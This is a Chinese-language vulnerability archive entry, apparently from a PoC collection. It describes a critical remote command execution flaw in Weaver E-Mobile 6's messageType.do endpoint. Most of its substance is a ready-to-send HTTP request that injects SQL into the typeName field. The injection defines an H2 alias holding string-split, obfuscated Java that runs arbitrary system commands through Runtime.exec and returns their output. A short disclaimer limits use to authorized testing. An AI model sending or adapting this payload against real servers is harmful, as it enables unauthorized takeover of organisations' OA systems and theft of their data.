---
title: 泛微E-MOBILE6 messageType.do命令执行漏洞
cve: ''
severity: 严重
type: 远程命令执行
vendor: 泛微
product: 泛微E-Mobile
published: '2023-06-06'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2023-4423.html
biupoc_url: https://poc.biu.life/ti/rVeXun1_on2U0Lyqb2J1f9X13TVjNTGcZ7dF8zSGzJ_b4eFC0v39dglvD_HBdAgkWDcL7SJpzxZTKsihoQ-lIITcyEQGo_t7otA9
references:
- https://www.ddpoc.com/DVB-2023-4423.html
---

# 泛微E-MOBILE6 messageType.do命令执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/rVeXun1_on2U0Lyqb2J1f9X13TVjNTGcZ7dF8zSGzJ_b4eFC0v39dglvD_HBdAgkWDcL7SJpzxZTKsihoQ-lIITcyEQGo_t7otA9) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：远程命令执行
- **影响产品**：泛微E-Mobile
- **收录日期**：2023-06-06
- **PoC 状态**：Public

## 描述

泛微统一移动平台e-mobile，由高端OA泛微专业研发，是业内领先的移动OA系统，提供移动审批，移动考勤，移动报表，企业微信等丰富办公应用，支持多种平台运行，面向不同行业、不同领域、不同用户提供丰富的移动应用。该系统messageType.do存在命令执行漏洞，攻击者可通过该漏洞获取服务器权限。

## PoC

```http
POST /messageType.do HTTP/1.1
Host: 
Accept: text/html, image/gif, image/jpeg, *; q=.2, */*; q=.2
Accept-Encoding: gzip
Connection: keep-alive
Content-Length: 1095
Content-Type: multipart/form-data; boundary=00content0boundary00
User-Agent: Java/1.8.0_371

--00content0boundary00
Content-Disposition: form-data; name="method"

create
--00content0boundary00
Content-Disposition: form-data; name="typeName"

1';CREATE ALIAS if not exists MzSNqKsZTagm AS CONCAT('void e(String cmd) throws java.la','ng.Exception{','Object curren','tRequest = Thre','ad.currentT','hread().getConte','xtClass','Loader().loadC','lass("com.caucho.server.dispatch.ServletInvocation").getMet','hod("getContextRequest").inv','oke(null);java.la','ng.reflect.Field _responseF = currentRequest.getCl','ass().getSuperc','lass().getDeclar','edField("_response");_responseF.setAcce','ssible(true);Object response = _responseF.get(currentRequest);java.la','ng.reflect.Method getWriterM = response.getCl','ass().getMethod("getWriter");java.i','o.Writer writer = (java.i','o.Writer)getWriterM.inv','oke(response);java.ut','il.Scan','ner scan','ner = (new java.util.Scann','er(Runt','ime.getRunt','ime().ex','ec(cmd).getInput','Stream())).useDelimiter("\\A");writer.write(scan','ner.hasNext()?sca','nner.next():"");}');CALL MzSNqKsZTagm('echo mht666');--
--00content0boundary00--
```

独立文件：[`pocs/2023/2023_泛微e-mobile6-messagetype-do命令执行漏洞.http`](../../pocs/2023/2023_泛微e-mobile6-messagetype-do命令执行漏洞.http)


## 参考链接

- https://www.ddpoc.com/DVB-2023-4423.html
